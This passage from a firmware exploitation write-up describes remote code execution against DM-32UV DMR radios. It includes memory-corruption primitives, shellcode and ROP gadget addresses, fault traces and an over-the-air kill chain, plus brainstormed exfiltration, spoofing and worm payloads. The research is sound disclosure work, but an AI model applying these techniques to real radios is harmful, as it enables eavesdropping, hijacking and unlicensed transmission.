  * **write4 (direct):** construct **2** — `pg_table[idx] = val`; attacker controls both `idx` and
    `val` → one 32-bit write anywhere.
  * **write-N (bug-derived):** construct **4** = the *real* bug #2 (DMR reassembly, fn `0x03024fd8`).
    The reassembler keeps an **uncapped running-offset counter** at `struct+0x384` and copies each
    received 10-byte block to `struct+0x5A+offset`, then `offset += 10`. When the offset reaches 810
    the copy lands **on the counter itself** — the attacker's 4 bytes become the new offset `V`, and
    every subsequent block writes 10 bytes to `struct+0x5A+V` = **any address, repeatable** (a linear
    write-N, stronger than a single write4).
* **Hardware evidence (construct 4, this session):** `PEEK 0x0004E000 = 0xC0FFEE42` (expected
  `0xC0FFEE42`) with the radio still alive — a value placed at a chosen far address, over the air-shaped
  path, no fault (target was mapped).
* **Chosen-address math:** `V = T − struct_base − 0x5A − 10`. Here `struct_base = pg_reasm = 0x2381C`,
  `T = 0x4E000` → `V = 0x2A780`; block 81 carries `V`, block 82 carries the value `0xC0FFEE42`.

```
 DMR reassembly struct (construct 4 / bug #2):

   struct+0x000  ┌──────────────────────────┐
                 │ header / other fields    │
   struct+0x05A  ├──────────────────────────┤ ◄─ data region: blocks 0..80 fill 810 bytes
                 │ reassembly data (810 B)  │
   struct+0x384  ├──────────────────────────┤ ◄─ RUNNING OFFSET (uint32, UNCAPPED)
                 │ offset counter           │     block 81 lands HERE → counter := V (attacker)
   struct+0x388  ├──────────────────────────┤
                 │ tail                     │
                 └──────────────────────────┘
        after the hijack, block 82+ writes to  struct+0x5A+V  ==  T  (ARBITRARY)
                 ┌──────────────────────────┐
         T ──►   │  0xC0FFEE42  (verified)  │   anywhere in the 32-bit space
                 └──────────────────────────┘
```
* **Why:** the counter is plain data adjacent to the buffer it indexes; corrupting it redirects the
  very loop that corrupted it (a self-referential write). The copy precedes the CRC checks, so the OOB
  happens before anything can reject the frame.

<a id="doc-firmware-writeups-exploit-primitives-md--13--indirect-call--callback-hijack-vtable-oriented-the-platforms-fsop"></a>
##### 1.3  Indirect-call / callback hijack ("vtable-oriented", the platform's FSOP)

* **Generic:** FSOP corrupts a `FILE` vtable so a later `fwrite`/`fclose` calls attacker code. There
  is **no libc stdio here**, so FSOP-proper does not exist. Its generalization does: **overwrite a
  function pointer stored in a struct, then let the program dereference-and-call it.**
* **This platform:** construct **3** — a buffer in an object sits adjacent to a control field and a
  `cb` function pointer; overflowing the buffer sets `cb`, which is then invoked.
* **Hardware evidence (construct 3, this session):**
  ```
  #RD0FAULT1 pc=42424242 lr=03036c0a r3=42424242
  ```
  `pc = 0x42424242` = the overwritten pointer; `lr = 0x03036c0a` = the **call site** inside the
  function (the address `jsr` pushed) — proving this is an **indirect CALL** hijack, distinct from the
  return-address smash of §1.1 (there `lr` = the attacker value).

```
 object overflow (construct 3):

   obj+0x00  ┌──────────────────────────┐ ◄─ data[16]  (memcpy dst, UNCLAMPED)
             │ 'C' 'C' ... (20 bytes)   │
   obj+0x10  ├──────────────────────────┤ ◄─ ctrl   := 'CCCC'
   obj+0x14  ├──────────────────────────┤ ◄─ cb ptr := 0x42424242   ← then  if(cb) cb();  → PC CONTROL
             └──────────────────────────┘
```
* **Real target on this firmware (not synthetic):** `dmrDataEnv_t` holds live function pointers that
  are called on every received packet — `env.packet(packet, ctx)`, `env.position(src, nmea, …)`,
  `env.notify(...)`, `env.txStart(...)`. This struct lives in RAM at a fixed address; a write-what-where
  (§1.2) that lands on `env.packet` turns the **next received DMR packet** into a control-flow hijack.
  This is the authentic FSOP analog here: a vtable-like dispatch table, corrupted by one primitive and
  fired by the normal RX path.

<a id="doc-firmware-writeups-exploit-primitives-md--14--code-injection-no-nx--direct-shellcode"></a>
##### 1.4  Code injection (no-NX) → direct shellcode

* **Generic:** when W^X is off, skip ROP entirely — put code in writable memory and jump to it.
* **This platform:** RAM is executable. We POKE shellcode to `pg_table` (`0x23450`) and set the §1.1
  return PC to `0x23450`. It runs. All six oracle payloads use this path.
* **Evidence:** every payload (serial WREKT, screen WREKT, beep, TX key-up, TX tone, Morse) executed
  from `0x23450`; benign ones *clean-return* to `0x03036D4C` so the radio keeps running — proof the
  injected code both **ran** and **returned cleanly**, not merely crashed.
* **Shellcode idiom (CSKYv2, position-independent via PC-relative `lrw`):**
  ```
  lrw r7, 0x030458b8   ; literal pool travels with the blob
  jsr r7               ; call firmware function (hal_delay_ms)
  ...
  lrw r3, 0x03036d4c   ; clean-return trampoline
  jmp r3
  ```
* **Why:** no page is marked non-executable, so the fetch at `0x23450` is a normal mapped fetch.

<a id="doc-firmware-writeups-exploit-primitives-md--15--rop--gadgets---fired-on-real-hardware-open25-build-2026-11-28"></a>
##### 1.5  ROP / gadgets  — **fired on real hardware (Open25 build, 2026-11-28)**

Not *needed* today (§1.4: RAM executes), but now **proven on the silicon** so the technique is on the
shelf — and because it is the honest answer to "could you still get code exec if a future build marked RAM
non-executable?". On CSKYv2 the useful gadget **terminators** are:

```
   rts                 ; == jmp r15     (return; consumes the next saved-PC slot)
   pop {rX.., r15}     ; load regs from the stack, then return  (load + pivot-ish)
   jmp rN / jsr rN     ; indirect, when rN is attacker-controlled
```

Because §1.1 already gives us the saved-register block **and** the words below it, the overflown task
stack doubles as a **ROP stack**: after the first `pop {r4-r11,r15}` returns into gadget #1, `SP` points
at the next attacker dword, so a gadget ending in `pop {.., r15}` consumes the following entries.

```
 task stack used as a ROP chain (after the §1.1 pop returns):

   sp+0x00  [ gadget #1 PC  ]  ← first saved r15 (return target)
   sp+0x04  [ data for #1   ]  ← popped by gadget #1's own  pop {..,r15}
   sp+0x08  [ gadget #2 PC  ]
   sp+0x0c  [ data for #2   ]
     ...        ...
```
**Fired on the real CK803S (2026-11-28, Open25 `classic-rxmon` build, debug-link construct 5).** A
construct-5 overflow (bug #1 geometry: 80-byte record; saved `r4-r11,r15` land at record offsets
84..120) set `r4 = 0xCAFEBABE` and the saved return PC to a **real firmware gadget**
`A = 0x0300DE00` (`radio_p25_tx_prepare+0xc`: `mov r0,r4 ; pop {r4,r15}`). On the epilogue the CPU
returned into gadget A, which **marshalled `r0 <- r4`** and then **popped the next `r4` and the return PC
off our ROP stack** (the overflow bytes just above the saved block), returning to a sentinel
`0xDEADBEEF`. The fault trace captured at the sentinel:
```
#RD0FAULT1 n=02 v=00000002 pc=deadbeee lr=deadbeef sp=0002e800
  r0=cafebabe r4=44444444 r5=41414141 r6=41414141 r7=41414141 r8=41414141 r9=41414141 r10=41414141 r11=41414141
```
Confound-free reading: `r0=cafebabe` could only be set by gadget A's `mov r0,r4` (nothing else on the
path touches r0); `pc=deadbeee` could only be reached by gadget A's `pop {r4,r15}` loading the return
slot from our rop stack; `r4=44444444` is the fresh value that same pop pulled from our stack; `r5-r11`
are the construct-5 saved-register fill. Together: **a real firmware gadget executed as a return-oriented
chain link on the silicon — no injected code.** Driver: `playground/host/itl.py ropchain`.

A **two-hop** variant (`itl.py ropchain2`) routes through the same gadget *twice* off one overflow
(`A → A → sentinel`): fault trace `r0=bbbb0002 r4=cccc0003 pc=deadbee e`, with `sp` advanced one extra pop
(`0x2e808` vs `0x2e800`). Reaching the second hop at all required the first hop's `pop {r4,r15}` to reload
`r15 = 0x0300DE00` from our stack and return there — so this proves the attacker's ROP stack drives
**successive** gadget invocations, not just one. (221 chainable `mov r0,r4 ; pop {…,r15}` gadgets exist in
this Open25 `.text` per `parser_audit/tools/gadget_scan.py`, so longer distinct-gadget chains are only a
stack-layout exercise.)

**Multi-gadget CLEAN-RETURN chain — FIRED ON HARDWARE 2026-11-28** (`itl.py cleanret`). It marshals via a
`jsr` call-gadget `0x304a058` (`hrc7000_audio_bits+0x28`: `jsr r7 ; pop {r4-r7,r15}`), calls a *live*
firmware routine `pg_benign_cb` (`0x3037cec`, bumps a counter at `0x24744`), and **the radio keeps
running** — proof is a PEEK delta (counter `0→1`) plus growing uptime on the same serial link with NO
fault, not a sentinel. The `rts`-loops-on-r15 subtlety is solved exactly as predicted: a `jsr` sets a real
return so the leaf routine re-enters the chain instead of looping. The one HW requirement beyond the
sentinel chains: because `pg_aprs_store` (construct 5) saves/restores `r4-r11`, the overflow must restore
the callee-saved **r6-r11** to their live originals (leaked via `itl.py fault3`) or the resumed
`hostlink_task` faults on a smashed `r8`; `r4/r5` are exempt (the poll-loop epilogue reloads them). The
chain resumes at the poll-loop epilogue `0x3036ff6` and unwinds normally. **Proof caveat (UNREPRODUCED 2026-11-29):** the 2026-11-28 success is in session notes but was never
saved to a durable log, and a 2026-11-29 re-run FAULTED (`v=2` at `pc=0x0304a060`) and rebooted the radio
instead of clean-returning (`cleanret-REPRO-ATTEMPT-2026-11-29.md`, §5 ledger). Root cause (mem-audit):
the flashed image matches the ELF, but cleanret's addresses are WRONG for it — `CR_CALL_GADGET 0x0304a058`
is `hrc7000_power_on_init` code (not a gadget) and `pg_benign_cb` is `0x03037cf8` not `0x03037cec`. The
driver is buggy, not the primitive; fix the addresses and re-run. Treat clean-return as UNREPRODUCED until then.

**DISTINCT-gadget chain — FIRED ON HARDWARE 2026-11-28** (`itl.py ropdistinct`): two *different* gadgets
`B=0x300edf0`(`movi r3,1; mov r0,r3; pop`) → `A=0x0300DE00`, one overflow, trace `r3=1` (only B) + `r0=marker`
(A) + `pc=sentinel` — closes "only one gadget reused". The stock two-gadget HR-C7000 register-write chains
remain `qemu-system-cskyv2`-only against the **stock** image (`parser_audit/STOCK_RCE_ROP.md`); the gadget
addresses here are Open25 `.text`.

**RF DELIVERY — FIRED OVER THE AIR 2026-11-28** (`CONFIG_PG_RF_HOOK=1` build, `hackrf/dmr_tx/ota_pg.py`): a
confirmed private DMR data frame to the radio's own ID, user-data `[DL_PG_TOKEN][selector][body]`, routes
via `pg_rf_feed` → `pg_aprs_store`. Persistent crash log confirmed (a) fault-oracle: `crash.pc=0xdeadc0de`
(OTA frame seized PC); (b) **OTA ROP gadget**: `crash.pc=0x0badbeee, crash.r0=0xc0ffee11, crash.r4=0x44444444`
— a real ROP gadget executed from an over-the-air frame. (Honest: the hook is an instrumented model of the
stock `addAprsRecord` bug, routing an own-ID token-tagged frame into `pg_aprs_store`; the OTA RX/reassembly
path and the PC/ROP control are real.) See [[dm32-ota-rx-test]].

**LOOPING-TX pivot — FIRED ON HARDWARE 2026-11-28** (`itl.py txloop`): injected shellcode drives
`radio_req_ptt(1/0)` (`0x0301477c`, the real keying path, posts to the radio task) 10× [300ms TX / 500ms
idle]; a HackRF RX capture resolved a clean ~10-pulse envelope — the payload keyed the radio's own
transmitter. Delivered OTA too (`hackrf/dmr_tx/ota_txloop.py`, shellcode in `pg_payload`, static RWE =
no-NX): the OTA frame deterministically executes it (debuglink dies = `hostlink_task` spinning), i.e.
**OTA RX → unsolicited TX, RF-CAPTURED CLEAN**. The one-HackRF TX/RX contention is solved by a
sleep-first shellcode: a `hal_delay_ms(10000)` head-start lets us TX the frame, detect the fire (debuglink
death) and open the RX window *before* the pulses — the capture then shows ~9 regular pulses at ~240ms
on / ~580ms idle (~820ms period) = the `10×[300/500ms]` loop, delivered entirely over the air. The spin
trips the watchdog and the radio self-recovers.

<a id="doc-firmware-writeups-exploit-primitives-md--16--stack-pivot-sp-control--fired-on-hardware-2026-11-28"></a>
##### 1.6  Stack pivot (SP control) — FIRED ON HARDWARE 2026-11-28

No plain `ld r14,(rX);rts` / `mov r14,r4;rts` gadget exists in this image (parser pivot scan: 0). The only SP<-memory path is the FreeRTOS C-SKY context-restore, reused as the pivot gadget. `PIVOT=0x10e38` (`ld.w r14,(r4,0x0); br port_restore`) with r4 attacker-controlled loads SP from `*(r4)`; `port_restore` (0x10de8) then restores a full exception frame off the pivoted stack (`cr4=EPC=M[sp+0x40]; cr2=EPSR=M[sp+0x3c]; r15=M[sp+0x38]; ldm r0-r13,(sp); sp+=0x44; rte -> PC=EPC, PSR=EPSR`) and `rte`s to EPC.

Fired via construct 5 (bug #1 geometry): the smashed epilogue `pop {r4-r11,r15}` sets saved r4 = pg_table 0x24748 (a pointer word holding NEWSP) and saved r15 = PIVOT. NEWSP = pg_reasm 0x24b14, where a fake exception frame is POKEd. HW fault trace:
```
#RD0FAULT1 v=00000008 pc=deadbeee psr=80000000 lr=15151515 sp=00024b58
  r0=c0ffee00 r1=11111111 ... r11=bbbbbbbb r12=cccccccc r13=dddddddd
```
`sp=0x00024b58` = pg_reasm(0x24b14)+0x44 — SP relocated into an attacker buffer (vs the ~0x2e800 task stack); r0-r13/lr/psr/pc are all the fake-frame values loaded by port_restore's `ldm` off the pivoted stack. Matches QEMU byte-for-byte. This is a CRASH-ORACLE pivot (ends on an unmapped sentinel -> fault -> watchdog reboot); fault vector v=8 (rte-into-unmapped) differs from v=2 on a direct saved-r15 smash. A clean-return pivot into live code is possible but NOT built. Driver: `playground/host/pivot/pivot_fire.py` (self-verifies the flashed image vs the ELF before firing).

<a id="doc-firmware-writeups-exploit-primitives-md--17--read-what-where--info-leak"></a>
##### 1.7  Read-what-where / info leak

* **Generic:** arbitrary read, usually to defeat ASLR.
* **This platform:** **not needed to exploit** — there is no ASLR, so every address is known from the
  ELF. For the bench we *have* an arbitrary read as an oracle: `DL_PG_PEEK(addr, n)` reads any mapped
  address (that is how construct 4's write was verified). A *bug-derived* arbitrary read (an unclamped
  length in a response/echo path that returns memory over the air) has **not** been confirmed in this
  firmware; we did not need one. Listed for completeness and marked accordingly.

---

<a id="doc-firmware-writeups-exploit-primitives-md--2-from-a-byte-on-the-air-to-pc-the-kill-chain"></a>
#### 2. From a byte on the air to PC (the kill chain)

```
   HackRF TX  ─►  HR-C7000 demod  ─►  dmrDataServiceRxBurst()  ─►  reassembly / APRS store
   (DMR frame)     (CC+sync gate)      (dest filter: own ID 123        │
                                        or TG 5; CRC-16 on header)      ▼
                                                             ┌──────────────────────────┐
                                             bug #2 (§1.2) ──│ write-what-where / write-N│──► corrupt
                                             bug #1 (§1.1) ──│ saved-r15 smash           │──► PC control
                                                             └──────────────────────────┘
                                                                        │
                                                                        ▼
                                              no-NX (§1.4): jump to injected RAM shellcode
                                              OR corrupt dmrDataEnv_t (§1.3): next packet = PC control
                                                                        │
                                                                        ▼
                                                            PAYLOAD ORACLE (RCE_WRITEUP.md)
```

The gates before the bug are real and must be satisfied (confirmed by RE): matching color code, MS/DM
sync, and the data-header **destination filter** — a private header to the radio's own DMR ID (123) or
a GROUP header to a TG in the RX list (TG 5). Past those, the two bugs feed the primitives above.
(The instrumented firmware reaches the *modelled* constructs over the debug link today; the RF hook —
`pg_rf_feed`, design in `scratchpad/RF_DELIVERY_DESIGN_NOTE.md` — routes the same crafted frame into
them over the air. That step is staged, not yet flashed.)

---

<a id="doc-firmware-writeups-exploit-primitives-md--3-payload-oracle--primitive-cross-reference"></a>
#### 3. Payload oracle ↔ primitive cross-reference

| Payload (effect) | Rides primitive | Clean-return? | Proven on HW |
|---|---|---|---|
| P1 WREKT down serial (debuglink readback) | §1.4 inject + §1.1 PC | yes (`0x03036D4C`) | ✅ |
| P2 "WREKT" on screen (channel-name string overwrite) | §1.4 + §1.2 write | yes | ✅ |
| P3 Imperial March via `beep_play_custom` | §1.4 inject | yes | ✅ |
| P4 TX key-up, verified on HackRF | §1.4 inject (drives radio SM) | yes | ✅ (carrier) |
| P5 TX tone | §1.4 inject | yes | ✅ (caveats) |
| **P6 Morse "WREKT" on green LED, 3 s pause, loops forever** | §1.4 inject (infinite, no return) | **no — terminal until reset** | built + statically verified; fire-on-HW pending |
| fault1 / fault3 / rce4 / rce5 | §1.1 / §1.3 / §1.2 / §1.1 | n/a (crash constructs) | ✅ |

---

<a id="doc-firmware-writeups-exploit-primitives-md--4-other-payloads-worth-building-brainstorm"></a>
#### 4. Other payloads worth building (brainstorm)

Grouped by CIA impact and bench risk. **Risk = chance of leaving the radio in a state a power-cycle
does not fix.** RAM-only effects are self-healing on reboot; anything that erases/writes flash is not.

**Low risk — recommended next (RAM-only, reversible on reboot):**
* **Codeplug / identity exfiltration** *(Confidentiality).* Shellcode walks the codeplug RAM (DMR ID,
  channels, contacts, zones) and streams it out the debug link / UART — the data-theft analog of P1.
  Read-only + serial out; cannot brick. Strong report value (shows a received frame can exfiltrate
  stored secrets).
* **Spoofed inbound message injection** *(Integrity).* Write a fabricated DMR text/APRS record into the
  RX message buffer so the UI displays an attacker-authored message from an arbitrary source ID — the
  social-engineering complement to the P2 screen overwrite. RAM-only.
* **Monitor / squelch-open** *(Integrity/stealth).* Flip the RAM squelch/monitor flag to force the
  receiver open (turn the radio into an always-on scanner/mic). Reverts on reboot.
* **Channel / zone hop** *(Integrity).* Write the active channel index to silently retune the radio
  (same class as the P2 string write). RAM-only.

**Medium risk (RAM-only but operationally disruptive):**
* **Soft-DoS / reboot loop.** A construct that spins or forces a fault on a timer — the destructive
  sibling of the benign Morse loop. Easy; mainly a denial demo.
* **TX admit / power-level override.** Clear the admit-criteria or raise TX power in RAM. RAM-only, but
  causes the radio to transmit where it normally would not — exercise care on licensed spectrum.

**High impact / high caution — describe, do not casually fire:**
* **DMR "worm" (self-propagation).** Receive the exploit frame → §1.4 → shellcode **re-transmits the
  same exploit frame** to the next radio. This is the headline impact for the report (radio-to-radio
  spread with no human in the loop). Needs the TX-data path wired and should only ever be tested
  conducted/attenuated, one owned radio to another. Document as a demonstrated-primitives *implication*
  first; build only deliberately.

**Explicitly NOT building — the persistent, high-risk outlier:**
* **Codepage / firmware adjustment (persistent flash modification).** You named this, and the call to
  leave it alone is right: a write primitive aimed at the **flash controller** to patch stored code is
  the only technique here that survives a power-cycle — and the only one that can **permanently brick**
  the radio. The sole recovery path on this platform is the bootloader at `0x03000000–0x0300BFFF`
  (never touched by the flasher); a mis-aimed flash erase/write that clips that region removes the one
  way back. If it is ever done, it must (a) be a *surgical, verified* write that provably cannot touch
  `0x03000000–0x0300BFFF`, (b) read-verify every word before and after, and (c) keep a known-good full
  dump staged for external reflash. **Per your instruction, this document does not implement it.**

---

<a id="doc-firmware-writeups-exploit-primitives-md--5-honesty-ledger"></a>
#### 5. Honesty ledger

* **Proven on the real CK803S (debug-link armed, fault trace or PEEK captured):** §1.1 (constructs 1 &
  5), §1.2 (constructs 2-style & 4), §1.3 (construct 3), §1.4 (all six payloads ran from RAM), **§1.5 a
  single-gadget ROP chain (2026-11-28): bug-#1-geometry overflow → real `.text` gadget `0x0300DE00`
  marshals `r0<-r4` and chains through its own `pop {r4,r15}` to an attacker PC — fault trace
  `r0=cafebabe pc=deadbeee`, no injected code.** **§1.6 stack pivot (2026-11-28): the FreeRTOS
  context-restore (`PIVOT 0x10e38`) reused as a pivot gadget relocates SP into an attacker buffer
  (`pg_reasm+0x44`) with a full fake-frame register load — HW fault trace `sp=0x00024b58`; crash-oracle
  (v=8, rte-into-unmapped), NOT a clean pivot into live code.**
* **Platform facts, tool-verified:** no canary (no `__stack_chk_*`, not in CMake), no-NX (`.ramfunc`
  RWE + empirical RAM execution), no-ASLR (static VMAs), memory map and bootloader recovery region
  (from the ELF).
* **Clean-return chain — UNREPRODUCED (2026-11-29 re-run FAULTED):** recorded HW-fired 2026-11-28 per
  session notes, but a 2026-11-29 re-run of `itl.py cleanret` on the flashed Open25 FAULTED (`v=2` at
  `pc=0x0304a060`) and REBOOTED the radio — `pg_benign_cb` counter not bumped, no clean return
  (`cleanret-REPRO-ATTEMPT-2026-11-29.md`). The P1 mem-audit (2026-11-29) found the DEFINITIVE cause: the
  flashed image byte-matches the `classic-rxmon` ELF, but cleanret's hardcoded constants are WRONG for it.
  `CR_CALL_GADGET 0x0304a058` is NOT a `jsr r7; pop` gadget — it is `hrc7000_power_on_init` code
  (`movi r3,48000; rotli; st.w r3,(r4,0x1b0)`), so the chain stored to attacker `r4=0x44444444` and
  faulted (`v=2` at 0x0304a060); and `pg_benign_cb` is actually at `0x03037cf8`, not `0x03037cec`
  (0x3037cec is inside `pg_aprs_store`). **Clean-return is UNREPRODUCED because its driver has stale/wrong
  addresses, NOT because the primitive is impossible.** To establish or refute it: find the real
  `jsr r7; pop {r4-r7,r15}` gadget, set `PG_BENIGN_CB=0x03037cf8`, and re-run. The stock multi-gadget register-write chains remain `qemu-system-cskyv2`-only
  (`STOCK_RCE_ROP.md`).
* **Reasoned, NOT fired on hardware:** §1.7 bug-derived arbitrary read — the one remaining un-fired
  primitive (§1.6 stack pivot is now HW-fired, `stack-pivot-DONE.md`). Stated plainly, not dressed up.
* **Modelled, not the stock binary:** constructs 4 & 5 faithfully reproduce the stock bugs' geometry
  (offsets `0x5A` / `0x384`; saved r15 @ buf+116) in the instrumented Open25 build; the stock-firmware
  addresses are `0x03024FD8` (reassembly) and `0x03061FDC` (`addAprsRecord`). QEMU does not trap bad
  fetch, so the *fault* evidence above comes from the hardware, not the emulator.


---

<a id="doc-firmware-writeups-exploit-primitives-ucos-md"></a>
## Firmware/writeups/EXPLOIT_PRIMITIVES_UCOS.md

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--exploit-primitives-re-modeled-for-the-µcos-iii-underpinnings-dm-32uv--ck803s"></a>
### Exploit primitives RE-MODELED for the µC/OS-III underpinnings (DM-32UV / CK803S)

**Authorized defensive research, owner's radio.** Companion/update to `EXPLOIT_PRIMITIVES.md`, which proved
every construct on the Open25 **FreeRTOS** build. The instrumented testbed and the **stock DM-32 both run
µC/OS-III (Micrium)**, not FreeRTOS — so every construct that touches RTOS internals (the context frame,
task stacks, the scheduler's restore path, callbacks) has been re-checked here against µC/OS as the stock
actually lays it out. Goal: high 1:1 fidelity BEFORE any OTA exploitation.

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--bottom-line"></a>
#### Bottom line
- **RTOS-INDEPENDENT constructs are unchanged** (they ride the C-SKY ABI / the platform, not the RTOS):
  §1.1 stack-overflow geometry, §1.2 write-what-where (both bugs are firmware-level), §1.4 no-NX code
  injection. The platform facts (no canary / no-NX / no-ASLR / MPU-not-MMU) are unchanged.
- **The context frame is the SAME geometry on FreeRTOS and µC/OS** (both C-SKY exception frames) and the
  testbed's frame is **reversed 1:1 from the stock restore epilogue @0x03002290** — VERIFIED LIVE on the
  radio (below). So frame-dependent control (PC/register restore) has the correct shape.
- **The stack pivot (§1.6) is RE-MODELED.** The FreeRTOS `port_restore` gadget (`PIVOT 0x10e38`,
  `port_restore 0x10de8`) does NOT exist in µC/OS. Its µC/OS replacement is cleaner and native:
  **corrupt a TCB's `StkPtr` (TCB+0) → the next `OSCtxSw`/`OSIntCtxSw` loads SP from it → the shared
  restore idiom reads an attacker fake-frame → full r0-r13 + r15 + PC + PSR.**
- **Still needs stock-binary RE (flagged):** the §1.5 ROP gadget addresses (re-find in the stock µC/OS
  `.text`, not Open25), and whether the §1.3 "deferred-callback drained by a task" is a real stock µC/OS
  mechanism (the firmware-level FSOP target `dmrDataEnv_t` is RTOS-independent and unchanged).

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--the-µcos-iii-c-sky-context-frame-the-lynchpin--verified-live-2026-11-30"></a>
#### The µC/OS-III C-SKY context frame (the lynchpin) — VERIFIED LIVE 2026-11-30
From `ucos3_playground/src/port/os_cpu_a.S`, reversed 1:1 from the stock (OSCtxSw @0x300225c, restore
@0x03002290). 68-byte (0x44) frame, SP = r14, low→high:
```
 0x00..0x37  r0 .. r13     (14 words)
 0x38        r15 (lr)
 0x3C        PSR  (EPSR, cr2)
 0x40        PC   (EPC,  cr4)
 restore: ld r0,(sp,0x40)->cr4(EPC); ld r0,(sp,0x3c)->cr2(EPSR); ld r15,(sp,0x38); ldm r0-r13,(sp); addi sp,68; rte
```
LIVE verification (blocked cds task, TCB @0x3a298, StkPtr @TCB+0 = 0x000110c0, peeked over the dbglink):
`+0x38 r15 = 0x030000e4` (.text), `+0x3C PSR = 0x80000141` (valid), `+0x40 PC = 0x030000e4` (= r15, the
voluntary-switch idiom), `+0x2c r11 = 0x0003a270` (the "event" flag the cds task pends on). The frame on
real silicon matches the model exactly. (Note: this is the SAME layout EXPLOIT_PRIMITIVES.md §1.6 used for
the FreeRTOS pivot — the C-SKY frame geometry is RTOS-agnostic; only the *code path* that restores it differs.)

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--construct-by-construct-re-model"></a>
#### Construct-by-construct re-model

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--11-linear-stack-overflow--full-register--pc-control--unchanged-rtos-independent"></a>
##### §1.1 Linear stack overflow → full register + PC control — UNCHANGED (RTOS-independent)
The epilogue `pop {r4-r11,r15}` is compiler-generated; bug#1 (`addAprsRecord`, saved r15 @ buf+116) is
firmware-level. µC/OS only supplies the task's stack (real µC/OS task stacks, pinned at the stock addrs in
the testbed, e.g. cds stack). Fidelity HIGH. The one µC/OS nuance: on a *clean-return* chain the resumed
task re-enters via the µC/OS scheduler's restore (above), not FreeRTOS's — matters only for clean-return,
not for the crash/PC-control proof.

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--12-write-what-where--write-n-bug2-reassembler--unchanged-firmware-level"></a>
##### §1.2 Write-what-where / write-N (bug#2 reassembler) — UNCHANGED (firmware-level)
The reassembler OOB (`struct+0x5A+offset`, uncapped counter @+0x384, struct @0x3bfd4) is firmware, not
RTOS. Already demonstrated RF-reachable on the µC/OS testbed (counter march 0→516 → self-hijack, see
`bug2-ota-ucos-RESULT.md`). Fidelity HIGH.

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--13-callback--indirect-call-hijack--red-in-the-stock-µcos-binary-2026-11-30"></a>
##### §1.3 Callback / indirect-call hijack — RE'd IN THE STOCK µC/OS BINARY (2026-11-30)
Scanned `emu/fw/GD25080ETIG.BIN` for indirect-call-via-RAM-pointer sites: **58 total**, 20 of them through
**singleton (fixed-address) objects**. Concrete targets:

- **defcb (the testbed's construct) — CONFIRMED REAL + 1:1.** Two deferred-callback slots in RAM at
  **0x0003e16c (slot B)** and **0x0003e174 (slot A)**, each `{fn @+0x0, arg @+0x4}`. The drain function at
  **0x03032aa0** does, per slot: `fn = *slot; arg = *(slot+4); jsr fn; *slot = 0` (call-then-clear) —
  calls at **0x03032ab6** (slot A) and **0x03032ac8** (slot B). The slot addresses are referenced ONLY by
  this drain's literal pool (0x03032b68/b6c), so 0x03032aa0 *is* the stock `Defcb_Drain`. This matches the
  testbed's `g_defcb.slot[2]` @0x3e174 + `Defcb_Drain` exactly. **WWW target (real): write fn→0x3e174,
  arg→0x3e178 (slot A) → the drain `jsr`s it (PC + arg control).** Open: the drain's calling CONTEXT (a
  dedicated task, as the testbed's SvcTask models, vs an inline post-processing handler) — the slots are
  written from a computed-address path not a literal, so the setter/caller chain is TBD; the *primitive*
  (write fn-ptr → dereference-and-call → clear) is confirmed regardless.
- **FSOP / vtable dispatch objects (dmrDataEnv class) — in the modem-shared AHB SRAM (0x18000000):**
  `0x18000834` (**8 method fn-ptrs** @+0x4,+0x10,+0x18,+0x1c,+0x34,+0x38,+0x70,+0x7c; called from
  0x03012f9e..0x03013888), `0x18000ab8` (**7 methods** @+0,+4,+8,+0x10,+0x14,+0x18,+0x24; from 0x030547xx),
  `0x18000a84` (1 method @+0x4; from the 0x03029-0x0302b data path incl. the call-gadget 0x0302ae88). Each
  is a live indirect-call-through-RAM-pointer table: **WWW onto a method slot → the next dispatch = PC
  control** (the authentic µC/OS FSOP analog; these live in SRAM the DMR data path uses).
- **OS_TMR.CallbackPtr — separate potential µC/OS target.** `CallbackPtr @ OS_TMR+0x8` (after Type +
  NamePtr; `CallbackPtrArg @+0xc`); `OSTmr_Task` calls it on expiry. The TESTBED disables timers
  (`OS_CFG_TMR_EN=0`), so it's not modeled there; **confirm whether the STOCK enables OS_TMR** (find
  OSTmr_Task + a `ld rN,(p_tmr,0x8); jsr rN`) — if so, a WWW onto a timer's CallbackPtr is another hijack.

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--14-code-injection-no-nx--unchanged-platform-level"></a>
##### §1.4 Code injection (no-NX) — UNCHANGED (platform-level)
RAM is RWE on this MPU-only part; inject + jump. RTOS-agnostic. Fidelity HIGH.

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--15-rop--re-found-in-the-stock-µcos-image-2026-11-30"></a>
##### §1.5 ROP — RE-FOUND in the stock µC/OS image (2026-11-30)
Gadget terminators (`rts`, `pop {..,r15}`, `jmp/jsr rN`) are ISA-level; the OLD proven addresses are
**Open25 FreeRTOS `.text`** (0x0300DE00, 0x304a058, …) and do NOT transfer. Re-scanned the **stock**
`emu/fw/GD25080ETIG.BIN` `.text` (XIP 0x03001000-0x03064000, flash offset = XIP−0x03000000; layout
confirmed: addAprsRecord @0x03061FDC = `push r4-r11,r15; subi r14,r14,100`) with
`parser_audit/tools/gadget_scan.py`. **Stock µC/OS gadget set (full r0-r3 arg control for ROP calls):**
- **Arg-marshal `rN <- controlled ; … ; pop {..,r15}`:** r0 = **134**, r1 = **50**, r2 = **64**, r3 = **31**.
  Verified example (the Open25 "A gadget" equivalent): **`0x03002132`** = `mov r0,r4 ; pop {r4,r15}`
  (tight, distance +1). Other tight r0<-r4: 0x03001b18, 0x03001b86, 0x0300400e.
- **Call-gadget (clean-return) `jsr rN ; … ; pop {..,r15}`:** **9 found**, all via r3, e.g.
  **`0x0302ae88`** = `jsr r3 ; pop {r4-r7,r15}` (call a firmware fn in r3, restore r4-r7, chain);
  `0x0305205a` = `jsr r3 ; pop {r15}` (minimal). Use the r3-marshals above to load the call target.
- **Pivot/restore:** the stock context-restore epilogue **@0x03002290** (reached via OSCtxSw @0x0300225c
  and the StkPtr-load pivot in §1.6) — the µC/OS replacement for FreeRTOS `port_restore`.
Scan artifacts: `scratchpad/stock_text.dis`, `scratchpad/stock_gadgets.txt`. The "task stack doubles as a
ROP stack" holds (same 0x44 frame). Clean-return must resume a **µC/OS** task through the scheduler restore
